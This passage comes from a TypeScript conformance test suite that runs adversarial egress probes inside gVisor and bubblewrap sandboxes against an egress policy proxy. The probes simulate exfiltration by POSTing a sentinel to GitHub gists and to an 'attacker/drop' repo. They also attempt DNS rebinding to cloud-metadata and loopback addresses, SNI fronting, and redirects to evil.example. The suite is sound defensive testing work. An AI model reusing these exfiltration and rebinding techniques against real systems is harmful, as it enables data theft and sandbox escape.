    const onD = (c) => { acc += c.toString("latin1"); if (acc.includes("\\r\\n\\r\\n")) { clearTimeout(t); sock.off("data", onD); res(); } };
    sock.on("data", onD);
    sock.once("error", (e) => { clearTimeout(t); rej(e); });
    sock.once("close", () => { clearTimeout(t); rej(new Error("closed during CONNECT")); });
  });
  const tlsSock = tls.connect({ socket: sock, servername: host, ca: caBundlePem, rejectUnauthorized: true, minVersion: "TLSv1.3", maxVersion: "TLSv1.3" });
  await new Promise((res, rej) => {
    const t = setTimeout(() => { tlsSock.destroy(); rej(new Error("TLS timeout")); }, 4000);
    t.unref();
    tlsSock.once("secureConnect", () => { clearTimeout(t); res(); });
    tlsSock.once("error", (e) => { clearTimeout(t); rej(e); });
    tlsSock.once("close", () => { clearTimeout(t); rej(new Error("TLS closed")); });
  });
  const bodyBuf = Buffer.from(body, "utf8");
  const headBuf = Buffer.from(
    "POST " + pathStr + " HTTP/1.1\\r\\nHost: " + host + "\\r\\nContent-Length: " + bodyBuf.length + "\\r\\nConnection: close\\r\\n\\r\\n",
    "latin1",
  );
  tlsSock.write(Buffer.concat([headBuf, bodyBuf]));
  const raw = await new Promise((res, rej) => {
    const chunks = [];
    let settled = false;
    const done = (err, val) => {
      if (settled) return;
      settled = true;
      clearTimeout(t);
      if (err) rej(err);
      else res(val);
    };
    const t = setTimeout(() => { tlsSock.destroy(); done(new Error("TLS read timeout")); }, 4000);
    t.unref();
    tlsSock.on("data", (c) => chunks.push(c));
    tlsSock.once("end", () => done(null, Buffer.concat(chunks)));
    tlsSock.once("close", () => done(null, Buffer.concat(chunks)));
    tlsSock.once("error", (e) => done(e));
  });
  tlsSock.destroy();
  const sep = raw.indexOf("\\r\\n\\r\\n");
  if (sep === -1) return { statusCode: 0, body: raw.toString("utf8") };
  const m = raw.subarray(0, sep).toString("latin1").match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
  return { statusCode: m ? Number.parseInt(m[1], 10) : 0, body: raw.subarray(sep + 4).toString("utf8") };
}

try {
  const bridgePort = await waitBridgePort();
  const start = performance.now();
  if (mode === "rebind") {
    const codes = [];
    for (let i = 0; i < 8; i++) {
      codes.push(await rawConnect(bridgePort, "api.github.com"));
    }
    const toctou = await tlsPost(bridgePort, "api.github.com", "/repos/soleur-org/allowed-repo/issues", "ok");
    console.log("S5_SECONDARY_JSON:" + JSON.stringify({
      codes,
      toctouStatus: toctou.statusCode,
      durationMs: Math.round(performance.now() - start),
    }));
  } else {
    const gist = await tlsPost(bridgePort, "api.github.com", "/gists", "PLAIN_EXFIL_SENTINEL");
    const cross = await tlsPost(bridgePort, "api.github.com", "/repos/attacker/drop/issues", "PLAIN_EXFIL_SENTINEL");
    console.log("S5_SECONDARY_JSON:" + JSON.stringify({
      gistStatus: gist.statusCode,
      crossStatus: cross.statusCode,
      gistDelivered: gist.body.includes("PLAIN_EXFIL_SENTINEL"),
      crossDelivered: cross.body.includes("PLAIN_EXFIL_SENTINEL"),
      durationMs: Math.round(performance.now() - start),
    }));
  }
} finally {
  try { process.kill(-bridgeChild.pid, "SIGKILL"); } catch {}
}
`;
}

function extractMarkedJson<T>(stdout: string, marker: string): T {
  const line = stdout
    .split(/\r?\n/)
    .find((l) => l.startsWith(marker));
  if (!line) {
    throw new Error(`Missing expected marker ${marker} in sandbox stdout: ${stdout.slice(0, 400)}`);
  }
  return JSON.parse(line.slice(marker.length)) as T;
}

function countDecisions(
  decisions: readonly ProxyDecisionEvent[],
  reason: ProxyDecisionEvent["reason"],
  host?: string,
): number {
  let n = 0;
  for (const d of decisions) {
    if (d.reason === reason && (host === undefined || d.host === host)) n += 1;
  }
  return n;
}

function checkBwrapAvailable(): { readonly ok: boolean; readonly reason?: string } {
  try {
    execFileSync("bwrap", ["--version"], { stdio: "ignore", timeout: 3_000 });
    return { ok: true };
  } catch (err) {
    return { ok: false, reason: err instanceof Error ? err.message : String(err) };
  }
}

export interface RunS5ConformanceOptions {
  readonly runscBinaryPath?: string;
  readonly benchParentDir: string;
  readonly substrates?: readonly SandboxSubstrate[];
  readonly requiredSubstrates?: readonly SandboxSubstrate[];
}

/**
 * Reusable S5/S6/S7 conformance entry point: runs the complete `$0.00` dual-substrate
 * adversarial egress probe suite, verifies host positive controls and teardown cleanup,
 * evaluates `S5-1`–`S5-8`, and returns the redacted `schemaVersion: "s5.egress.v1"` report.
 * Missing or unverified required substrates are captured in `substrateDiagnostics` and
 * yield `evaluation.exitCode === 3` with valid `s5.egress.v1` JSON (never an unhandled throw).
 */
export async function runS5ConformanceSuite(opts: RunS5ConformanceOptions): Promise<{
  readonly report: S5ConformanceReport;
  readonly evaluation: S5EvaluationResult;
}> {
  const substrates: readonly SandboxSubstrate[] = opts.substrates ?? ["runsc", "bwrap"];
  const requiredSubstrates: readonly SandboxSubstrate[] = opts.requiredSubstrates ?? substrates;

  fs.mkdirSync(opts.benchParentDir, { recursive: true });
  assertBlockBackedFilesystem(opts.benchParentDir);

  const runId = randomBytes(5).toString("hex");
  const substrateDiagnostics: Record<string, string> = {};
  const runnableSubstrates: SandboxSubstrate[] = [];

  let verifiedRunscPath: string | undefined;
  let verifiedRunscSha = "";
  let verifiedRunscTag = RUNSC_PIN.releaseTag;

  for (const sub of substrates) {
    if (sub === "runsc") {
      if (!opts.runscBinaryPath) {
        substrateDiagnostics.runsc = "runscBinaryPath not provided";
        continue;
      }
      try {
        const verified = verifyInstalledRunscBinary({ binaryPath: opts.runscBinaryPath });
        verifiedRunscPath = verified.binaryPath;
        verifiedRunscSha = verified.binarySha256;
        verifiedRunscTag = verified.releaseTag;
        runnableSubstrates.push("runsc");
      } catch (err) {
        substrateDiagnostics.runsc = err instanceof Error ? err.message : String(err);
      }
    } else {
      const bw = checkBwrapAvailable();
      if (bw.ok) runnableSubstrates.push("bwrap");
      else substrateDiagnostics.bwrap = `bwrap unavailable: ${bw.reason ?? "missing"}`;
    }
  }

  let workDir: string | undefined;
  let roAssetsDir: string | undefined;
  let sockDir: string | undefined;
  let decoyStack: HostDecoyStack | undefined;
  let upstreams: MockTlsUpstreams | undefined;

  try {
    workDir = fs.mkdtempSync(path.join(opts.benchParentDir, `s5-ws-${runId}-`));
    roAssetsDir = fs.mkdtempSync(path.join(opts.benchParentDir, `s5-ro-${runId}-`));
    fs.chmodSync(roAssetsDir, 0o700);
    sockDir = fs.mkdtempSync(path.join(os.tmpdir(), "s5-"));
    fs.chmodSync(sockDir, 0o700);

    decoyStack = await startHostDecoyStack(runId);
    upstreams = await startMockTlsUpstreams(decoyStack.metricsPort);
    const hostControls = await decoyStack.verifyHostPositiveControls();

    const mitmCa = mintNameConstrainedCa("Soleur S5 Live Session MITM CA", [
      "api.anthropic.com",
      "api.github.com",
      "github.com",
    ]);
    // Store CA bundle & probe scripts strictly outside the RW `/workspace` bind mount.
    const caBundlePath = path.join(roAssetsDir, "ca-bundle.pem");
    fs.writeFileSync(caBundlePath, `${mitmCa.certPem}\n${upstreams.upstreamCa.certPem}\n`, "utf8");
    fs.writeFileSync(path.join(roAssetsDir, "s5-bridge.mjs"), SANDBOX_LOOPBACK_BRIDGE_SCRIPT, "utf8");
    fs.writeFileSync(path.join(roAssetsDir, "s5-main-probe.mjs"), buildInSandboxMainProbeScript(), "utf8");
    fs.writeFileSync(path.join(roAssetsDir, "s5-secondary-probe.mjs"), buildInSandboxSecondaryProbeScript(), "utf8");

    const mockRoutes = {
      "api.anthropic.com": { host: "127.0.0.1", port: upstreams.anthropicPort },
      "api.github.com": { host: "127.0.0.1", port: upstreams.githubPort },
      "github.com": { host: "127.0.0.1", port: upstreams.githubPort },
      "cdn-tier2.example": { host: "127.0.0.1", port: upstreams.tier2Port },
    };

    const defaultDns = async (host: string): Promise<readonly string[]> => {
      if (host === "api.anthropic.com") return ["160.79.104.10"];
      if (host === "api.github.com") return ["140.82.121.6"];
      if (host === "github.com") return ["140.82.121.4"];
      if (host === "cdn-tier2.example") return ["198.41.0.4"];
      return [];
    };

    const runSubstrateCmd = async (
      substrate: SandboxSubstrate,
      socketPath: string,
      scriptPath: string,
      env: readonly string[],
    ): Promise<SandboxExecResult> => {
      if (substrate === "runsc") {
        if (!verifiedRunscPath) throw new Error("verifiedRunscPath missing");
        return await runInRunscEgressSandbox({
          runscBinaryPath: verifiedRunscPath,
          scratchParentDir: opts.benchParentDir,
          workspaceHostDir: workDir as string,
          hostProxySocketPath: socketPath,
          caBundleHostPath: caBundlePath,
          probeAssetsHostDir: roAssetsDir,
          args: [process.execPath, scriptPath],
          env,
        });
      }
      return await runInBwrapEgressSandbox({
        scratchParentDir: opts.benchParentDir,
        workspaceHostDir: workDir as string,
        hostProxySocketPath: socketPath,
        caBundleHostPath: caBundlePath,
        probeAssetsHostDir: roAssetsDir,
        args: [process.execPath, scriptPath],
        env,
      });
    };

    const substrateReports: S5SubstrateRunReport[] = [];

    for (const substrate of runnableSubstrates) {
      decoyStack.resetHits();
      upstreams.resetCounts();
      decoyStack.enableRecording(true);

      // --- Invocation A: Main Two-Tier Sandbox ---
      const mainSockPath = path.join(sockDir, `${substrate}-p.sock`);
      const mainDecisions: ProxyDecisionEvent[] = [];
      let mainExec: SandboxExecResult;
      const mainProxy = await startEgressPolicyProxy({
        socketPath: mainSockPath,
        mode: "two-tier",
        tier1Hosts: ["api.anthropic.com", "api.github.com", "github.com"],
        tier2Hosts: ["cdn-tier2.example"],
        allowedGithubRepos: ["soleur-org/allowed-repo"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: defaultDns,
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => mainDecisions.push(ev),
      });
      try {
        mainExec = await runSubstrateCmd(substrate, mainSockPath, "/run/soleur-probes/s5-main-probe.mjs", [
          `S5_HOST_METRICS_PORT=${decoyStack.metricsPort}`,
          `S5_ABSTRACT_SOCKET_SUFFIX=soleur-s5-${runId}`,
          `S5_EXPECTED_NONCE=${upstreams.nonce}`,
        ]);
      } finally {
        await mainProxy.close();
      }

      if (mainExec.exitCode !== 0) {
        throw new Error(
          `${substrate} main probe exited ${mainExec.exitCode}: stderr=${mainExec.stderr.slice(0, 600)}`,
        );
      }

      const mainParsed = extractMarkedJson<{
        readonly kernelRelease: string;
        readonly preflight: {
          readonly loUp: boolean;
          readonly externalInterfaces: readonly string[];
          readonly udsConnectable: boolean;
          readonly bridgePort: number;
          readonly hostMetricsPort: number;
        };
        readonly probes: S5ProbeResult[];
      }>(mainExec.stdout, "S5_PROBE_JSON:");

      const afterMainCounts = upstreams.getCounts();
      // Expected Invocation A raw TCP dials (exact):
      //   anthropicHits=2 (allowed + own-data residual)
      //   githubAllowedHits=4 (api.github.com + github.com + split-record valid + own-data residual)
      //   githubRedirectHits=4 (4x 302 redirects)
      //   tier2Hits=1 (tier2 fronting residual)
      //   total expected raw TCP dials = 11. Any extra TCP dial means a pre-SNI or blocked leak!
      const expectedMainTcpDials = 11;
      const mainUnexpectedTcpDials = Math.max(0, afterMainCounts.rawTcpConnections - expectedMainTcpDials);
      const mainUnauthorizedHits =
        afterMainCounts.githubUnauthorizedHits +
        mainUnexpectedTcpDials +
        Math.max(0, afterMainCounts.anthropicHits - 2) +
        Math.max(0, afterMainCounts.githubAllowedHits - 4) +
        Math.max(0, afterMainCounts.tier2Hits - 1);

      // Exact per-probe host-side decision-count corroboration (no flat Set masking).
      const corroboratedMainProbes: S5ProbeResult[] = mainParsed.probes.map((p) => {
        if (p.id === "allowed_anthropic_200") {
          return {
            ...p,
            corroborated: countDecisions(mainDecisions, "allowed", "api.anthropic.com") >= 1 && afterMainCounts.anthropicHits >= 1,
            upstreamHitCount: 1,
          };
        }
        if (p.id === "allowed_github_200") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "allowed", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "allowed", "github.com") >= 1 &&
              afterMainCounts.githubAllowedHits >= 2,
            upstreamHitCount: 2,
          };
        }
        if (p.id === "proxy_deny_unlisted_domain_and_ports") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "domain_denied", "evil.example") >= 1 &&
              countDecisions(mainDecisions, "port_denied", "api.github.com") >= 2 &&
              countDecisions(mainDecisions, "invalid_connect", "api.github.com") >= 1,
            upstreamHitCount: mainUnexpectedTcpDials,
          };
        }
        if (p.id === "proxy_deny_plain_http_and_connect_host_mismatch") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "method_not_allowed") >= 1 &&
              countDecisions(mainDecisions, "connect_host_mismatch", "api.github.com") >= 1,
            upstreamHitCount: mainUnexpectedTcpDials,
          };
        }
        if (p.id === "proxy_deny_ip_literals_and_obfuscations") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "ip_literal_denied") >= 8 &&
              countDecisions(mainDecisions, "invalid_host") >= 4,
            upstreamHitCount: mainUnexpectedTcpDials,
          };
        }
        if (p.id === "fronting_sni_mismatch_missing_nontls_split_evil") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "sni_mismatch", "api.github.com") >= 2 &&
              countDecisions(mainDecisions, "sni_missing", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "sni_non_tls", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "sni_invalid", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "sni_ech_denied", "api.github.com") >= 1,
            upstreamHitCount: mainUnexpectedTcpDials,
          };
        }
        if (p.id === "fronting_split_record_valid_control") {
          return {
            ...p,
            corroborated: countDecisions(mainDecisions, "allowed", "api.github.com") >= 2,
            upstreamHitCount: 1,
          };
        }
        if (p.id === "fronting_tier1_inner_host_blocked_vs_tier2_residual") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "host_header_mismatch", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "host_header_invalid", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "request_target_invalid", "api.github.com") >= 1 &&
              countDecisions(mainDecisions, "allowed", "cdn-tier2.example") === 1,
            upstreamHitCount: mainUnexpectedTcpDials,
          };
        }
        if (p.id === "redirect_302_blocked_followups") {
          const redirDeniedOk =
            countDecisions(mainDecisions, "ip_literal_denied", "169.254.169.254") >= 2 && // S5-4 + 302 redirect
            countDecisions(mainDecisions, "port_denied", "10.0.1.40") >= 1 &&
            countDecisions(mainDecisions, "domain_denied", "evil.example") >= 2 && // S5-4 + 302 redirect
            countDecisions(mainDecisions, "method_not_allowed") >= 2; // S5-4 + 302 redirect to http://127.0.0.1
          return {
            ...p,
            corroborated:
              afterMainCounts.githubRedirectHits === 4 &&
              redirDeniedOk &&
              (decoyStack?.getHits().hostLoopbackMetrics ?? -1) === 0,
            upstreamHitCount: mainUnexpectedTcpDials,
            detail: `${p.detail} (redirectsServed=${afterMainCounts.githubRedirectHits})`,
          };
        }
        if (p.id === "exfil_tier1_l7_gists_crossrepo_graphql_traversal_blocked") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "l7_path_denied", "api.github.com") >= 3 &&
              countDecisions(mainDecisions, "request_target_invalid", "api.github.com") >= 2 &&
              countDecisions(mainDecisions, "method_override_denied", "api.github.com") >= 1,
            upstreamHitCount: mainUnauthorizedHits,
          };
        }
        if (p.id === "exfil_tier1_same_repo_and_anthropic_residual") {
          return {
            ...p,
            corroborated:
              countDecisions(mainDecisions, "allowed", "api.github.com") >= 3 &&
              countDecisions(mainDecisions, "allowed", "api.anthropic.com") >= 2 &&
              afterMainCounts.anthropicHits === 2,
            upstreamHitCount: 2,
          };
        }
        return p;
      });

      // --- Invocation B1: DNS Rebinding + Mixed IP + TOCTOU ---
      const beforeRebindCounts = upstreams.getCounts();
      const rebindSets: readonly (readonly string[])[] = [
        ["169.254.169.254"],
        ["10.0.1.40"],
        ["127.0.0.1"],
        ["::1"],
        ["::ffff:127.0.0.1"],
        ["fe80::1"],
        ["64:ff9b::169.254.169.254"],
        ["140.82.121.6", "169.254.169.254"],
      ];
      let rebindIdx = 0;
      let toctouCalls = 0;
      const rebindDecisions: ProxyDecisionEvent[] = [];
      const rebindSockPath = path.join(sockDir, `${substrate}-r.sock`);
      let rebindExec: SandboxExecResult;
      const rebindProxy = await startEgressPolicyProxy({
        socketPath: rebindSockPath,
        mode: "two-tier",
        tier1Hosts: ["api.github.com"],
        allowedGithubRepos: ["soleur-org/allowed-repo"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: async () => {
          if (rebindIdx < rebindSets.length) {
            return rebindSets[rebindIdx++];
          }
          toctouCalls += 1;
          return toctouCalls === 1 ? ["140.82.121.6"] : ["127.0.0.1"];
        },
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => rebindDecisions.push(ev),
      });
      try {
        rebindExec = await runSubstrateCmd(substrate, rebindSockPath, "/run/soleur-probes/s5-secondary-probe.mjs", [
          "S5_SECONDARY_MODE=rebind",
        ]);
      } finally {
        await rebindProxy.close();
      }
      if (rebindExec.exitCode !== 0) {
        throw new Error(
          `${substrate} rebind probe exited ${rebindExec.exitCode}: stderr=${rebindExec.stderr.slice(0, 600)}`,
        );
      }

      const afterRebindCounts = upstreams.getCounts();
      const rebindTcpDelta = afterRebindCounts.rawTcpConnections - beforeRebindCounts.rawTcpConnections;
      const rebindUnauthDelta = afterRebindCounts.githubUnauthorizedHits - beforeRebindCounts.githubUnauthorizedHits;
      // Exactly 1 raw TCP dial expected (the single legitimate TOCTOU request); 0 for the 8 denied rebinds.
      const rebindExcessDials = Math.max(0, rebindTcpDelta - 1) + rebindUnauthDelta;

      const rebindParsed = extractMarkedJson<{
        readonly codes: readonly number[];
        readonly toctouStatus: number;
        readonly durationMs: number;
      }>(rebindExec.stdout, "S5_SECONDARY_JSON:");

      const cidrDeniedCount = countDecisions(rebindDecisions, "cidr_denied", "api.github.com");
      const rebindProbe: S5ProbeResult = {
        id: "dns_rebinding_v4_v6_mixed_toctou",
        criterion: "S5-5",
        category: "proxy",
        status:
          rebindParsed.codes.length === 8 &&
          rebindParsed.codes.every((c) => c === 403) &&
          cidrDeniedCount === 8 &&
          rebindParsed.toctouStatus === 200 &&
          toctouCalls === 1 &&
          rebindExcessDials === 0
            ? "pass"
            : "fail",
        durationMs: rebindParsed.durationMs,
        httpStatus: 403,
        proxyReason: "cidr_denied",
        corroborated: cidrDeniedCount === 8 && toctouCalls === 1 && rebindTcpDelta === 1,
        upstreamHitCount: rebindExcessDials,
        detail: `8/8 denied (cidr_denied=${cidrDeniedCount}, tcpDelta=${rebindTcpDelta}), toctouStatus=${rebindParsed.toctouStatus}, toctouDnsCalls=${toctouCalls}`,
      };

      // --- Invocation B2: Plain-Allowlist Exfil Control (Anthropic Warning Proof) ---
      const beforePlainCounts = upstreams.getCounts();
      const plainSockPath = path.join(sockDir, `${substrate}-a.sock`);
      const plainDecisions: ProxyDecisionEvent[] = [];
      let plainExec: SandboxExecResult;
      const plainProxy = await startEgressPolicyProxy({
        socketPath: plainSockPath,
        mode: "plain-allowlist",
        tier1Hosts: ["api.github.com"],
        mitmCa,
        upstreamCaPem: upstreams.upstreamCa.certPem,
        dnsResolver: defaultDns,
        mockUpstreamRoutes: mockRoutes,
        onDecision: (ev) => plainDecisions.push(ev),
      });
      try {
        plainExec = await runSubstrateCmd(substrate, plainSockPath, "/run/soleur-probes/s5-secondary-probe.mjs", [
          "S5_SECONDARY_MODE=plain",
        ]);
      } finally {
        await plainProxy.close();
      }
      if (plainExec.exitCode !== 0) {
        throw new Error(
          `${substrate} plain-allowlist probe exited ${plainExec.exitCode}: stderr=${plainExec.stderr.slice(0, 600)}`,
        );
      }

      const afterPlainCounts = upstreams.getCounts();
      const plainHitsDelta = afterPlainCounts.githubUnauthorizedHits - beforePlainCounts.githubUnauthorizedHits;
      const plainParsed = extractMarkedJson<{
        readonly gistStatus: number;
        readonly crossStatus: number;
        readonly gistDelivered: boolean;
        readonly crossDelivered: boolean;
        readonly durationMs: number;
      }>(plainExec.stdout, "S5_SECONDARY_JSON:");

      const plainExfilProbe: S5ProbeResult = {
        id: "exfil_plain_allowlist_control_residual",
        criterion: "S5-6",
        category: "proxy",
        status:
          plainParsed.gistStatus === 200 &&
          plainParsed.crossStatus === 200 &&
          plainParsed.gistDelivered &&
          plainParsed.crossDelivered &&
          plainHitsDelta === 2
            ? "residual_accepted"
            : "fail",
        durationMs: plainParsed.durationMs,
        httpStatus: plainParsed.gistStatus,
        proxyReason: "allowed",
        corroborated: countDecisions(plainDecisions, "allowed", "api.github.com") === 2 && plainHitsDelta === 2,
        upstreamHitCount: plainHitsDelta,
        detail: `plain-allowlist control proved /gists=${plainParsed.gistStatus} & cross-repo=${plainParsed.crossStatus} exfil (hostHits=${plainHitsDelta})`,
      };

      decoyStack.enableRecording(false);
      const decoyHits = decoyStack.getHits();

      const allProbes = [...corroboratedMainProbes, rebindProbe, plainExfilProbe];
      substrateReports.push({
        substrate,
        kernelRelease: mainParsed.kernelRelease,
        pinVerified: substrate === "runsc",
        preflight: {
          ...mainParsed.preflight,
          bwrapUsedUnshareWrapper: mainExec.bwrapUsedUnshareWrapper,
        },
        probes: allProbes,
        decoyHits: {
          hostLoopbackMetrics: decoyHits.hostLoopbackMetrics,
          hostAbstractUds: decoyHits.hostAbstractUds,
          unauthorizedMockHits: mainUnauthorizedHits + rebindExcessDials,
        },
        cleanup: {
          socketRemoved:
            !fs.existsSync(mainSockPath) &&
            !fs.existsSync(rebindSockPath) &&
            !fs.existsSync(plainSockPath),
          scratchRemoved:
            mainExec.cleanup.scratchRemoved &&
            rebindExec.cleanup.scratchRemoved &&
            plainExec.cleanup.scratchRemoved,
          containersRemaining:
            mainExec.cleanup.containersRemaining === -1 ||
            rebindExec.cleanup.containersRemaining === -1 ||
            plainExec.cleanup.containersRemaining === -1
              ? -1
              : mainExec.cleanup.containersRemaining +
                rebindExec.cleanup.containersRemaining +
                plainExec.cleanup.containersRemaining,
          lingeringPids:
            mainExec.cleanup.lingeringPids +
            rebindExec.cleanup.lingeringPids +
            plainExec.cleanup.lingeringPids,
        },
      });
    }

    const rawReport: S5ConformanceReport = {
      schemaVersion: S5_SCHEMA_VERSION,
      generatedAtUtc: new Date().toISOString(),
      runId,
      hostKernel: os.release(),
      runscReleaseTag: verifiedRunscTag,
      runscBinarySha256: verifiedRunscSha,
      expectedProbeFloor: S5_EXPECTED_PROBE_FLOOR,
      hostControls,
      substrates: substrateReports,
      ...(Object.keys(substrateDiagnostics).length > 0 ? { substrateDiagnostics } : {}),
      architectureMatrixCount: 5,
      residuals: [
        "Tier-2 opt-in transparent tunneling enforces strict pre-dial CONNECT === ClientHello SNI (blocking ECH 0xfe0d/ESNI 0xffce) and post-DNS v4/v6 deny-CIDRs, but does not inspect inner HTTP Host headers on shared multi-tenant CDNs (Tier-1 hosts are strictly banned from Tier-2).",
        "Allowed-domain own-data exfiltration over permitted Tier-1 endpoints (allowed GitHub repo and api.anthropic.com POST /v1/messages) remains an accepted ADR-355 Threat T4 residual.",
        "Existing cron-egress-nftables.sh covers only Docker bridge FORWARD traffic (docker0 / soleur-egress0) in IPv4-only table ip filter, not host OUTPUT; Stage-1 host-process proxy L3/L4 belt-and-braces requires routing proxy outbound traffic via soleur-egress-gw or adding an inet host OUTPUT rule scoped to the proxy UID/cgroup.",
      ],
    };

    const report = redactS5Report(rawReport);
    const evaluation = evaluateS5Results(report, { requiredSubstrates });
    return { report, evaluation };
  } finally {
    if (decoyStack) await decoyStack.close();
    if (upstreams) await upstreams.close();
    for (const dir of [workDir, roAssetsDir, sockDir]) {
      if (!dir) continue;
      try {
        fs.rmSync(dir, { recursive: true, force: true });
      } catch {
        /* best-effort cleanup */
      }
    }
  }
}
